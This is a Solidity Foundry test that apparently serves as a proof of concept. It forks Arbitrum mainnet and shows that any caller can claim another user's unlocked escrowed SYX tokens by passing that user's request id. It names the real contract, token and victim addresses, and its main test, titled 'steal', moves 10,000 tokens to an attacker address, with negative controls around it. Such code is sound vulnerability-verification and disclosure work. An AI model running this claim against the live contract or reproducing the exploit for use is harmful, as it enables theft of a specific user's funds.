// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IEscrowedSYX {
    function unlocked(bytes32 requestId) external view returns (uint256);
    function getRequestId(address user, uint256 index) external pure returns (bytes32);
    function unlockRequests(bytes32 requestId) external view returns (uint256 amount, uint256 claimed, uint256 requestTime);
    function claimUnlocked(bytes32[] calldata requestIds) external;
    function unlockRequestCount(address user) external view returns (uint256);
    function paused() external view returns (bool);
    function balanceOf(address) external view returns (uint256);
    function TOKEN() external view returns (address);
    function lockPeriod() external view returns (uint256);
    function unlockPeriod() external view returns (uint256);
    function percUnlockAtRelease() external view returns (uint256);
    function reservedForUnlock() external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

contract FreshSynthExTest is Test {
    address constant ESSYX = 0xd4b3e086ad2132aCFd51b692ee3c58DA84218888;
    address constant SYX = 0x18Fa738852eDa3FE309459c97782c44aFa5C199b;
    address constant VICTIM = 0x25d5c669c18C13CD09ee4576E1B5D2f35fE5d2c7;
    address constant ATTACKER = address(0xBEEF);
    uint256 constant PIN = 536383473;
    bytes32 constant REQ = 0xfc2b6bc93d57f826632c4b23b260873b3a01c12dae7b2fd93b1f5e7de03d05f4;

    function setUp() public {
        vm.createSelectFork("https://arb1.arbitrum.io/rpc", PIN);
    }

    function test_fresh_steal_and_negative_controls() public {
        IEscrowedSYX es = IEscrowedSYX(ESSYX);
        IERC20 syx = IERC20(SYX);
        emit log_named_uint("evm_block_number_l1", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        require(block.chainid == 42161, "chain");
        require(es.getRequestId(VICTIM, 0) == REQ, "reqid");
        require(es.unlocked(REQ) == 10_000e18, "unlocked");
        require(syx.balanceOf(ESSYX) == 10_000_000e18, "essyx balance");
        require(syx.totalSupply() == 10_000_000e18, "supply");
        require(syx.balanceOf(VICTIM) == 0, "victim syx before");
        require(!es.paused(), "paused");

        // negative control: wrong request id gets nothing (does not exist -> reverts)
        bytes32[] memory badIds = new bytes32[](1);
        badIds[0] = keccak256("nope");
        vm.prank(ATTACKER);
        vm.expectRevert();
        es.claimUnlocked(badIds);

        // steal
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = REQ;
        vm.prank(ATTACKER);
        uint256 g0 = gasleft();
        es.claimUnlocked(ids);
        uint256 gasUsed = g0 - gasleft();
        require(syx.balanceOf(ATTACKER) == 10_000e18, "attacker syx");
        require(es.unlocked(REQ) == 0, "claimable zero");
        (uint256 amount, uint256 claimed, uint256 rt) = es.unlockRequests(REQ);
        require(amount == 10_000e18 && claimed == 10_000e18 && rt == 1695435176, "req state");
        require(es.reservedForUnlock() == 0, "reserved");
        require(syx.balanceOf(ESSYX) == 9_990_000e18, "essyx after");
        require(syx.balanceOf(VICTIM) == 0, "victim syx after");

        // negative control: victim/attacker second claim yields 0 (no revert, no transfer)
        uint256 balBefore = syx.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        es.claimUnlocked(ids);
        require(syx.balanceOf(ATTACKER) == balBefore, "second claim zero");
        vm.prank(VICTIM);
        es.claimUnlocked(ids);
        require(syx.balanceOf(VICTIM) == 0, "victim zero");
        require(es.unlocked(REQ) == 0, "still zero");

        emit log_named_uint("pin", PIN);
        emit log_named_uint("gas_claimUnlocked", gasUsed);
        emit log_named_uint("attacker_syx", syx.balanceOf(ATTACKER));
        emit log_named_uint("reserved_for_unlock", es.reservedForUnlock());
        emit log_named_uint("essyx_syx_after", syx.balanceOf(ESSYX));
        emit log_named_uint("unlocked_after", es.unlocked(REQ));
    }

    function test_cannot_claim_unmatured_or_pause() public {
        IEscrowedSYX es = IEscrowedSYX(ESSYX);
        // warp before maturity? requestTime 1695435176 + 15552000 = 1710987176; at pin timestamp ~1798142744 matured
        vm.warp(1695435176 + 15552000 - 1);
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = REQ;
        vm.prank(ATTACKER);
        vm.expectRevert();
        es.claimUnlocked(ids);
        // random caller cannot pause (onlyL2Admin)
        vm.prank(ATTACKER);
        (bool ok,) = ESSYX.call(abi.encodeWithSignature("pause()"));
        require(!ok, "pause should revert");
    }
}
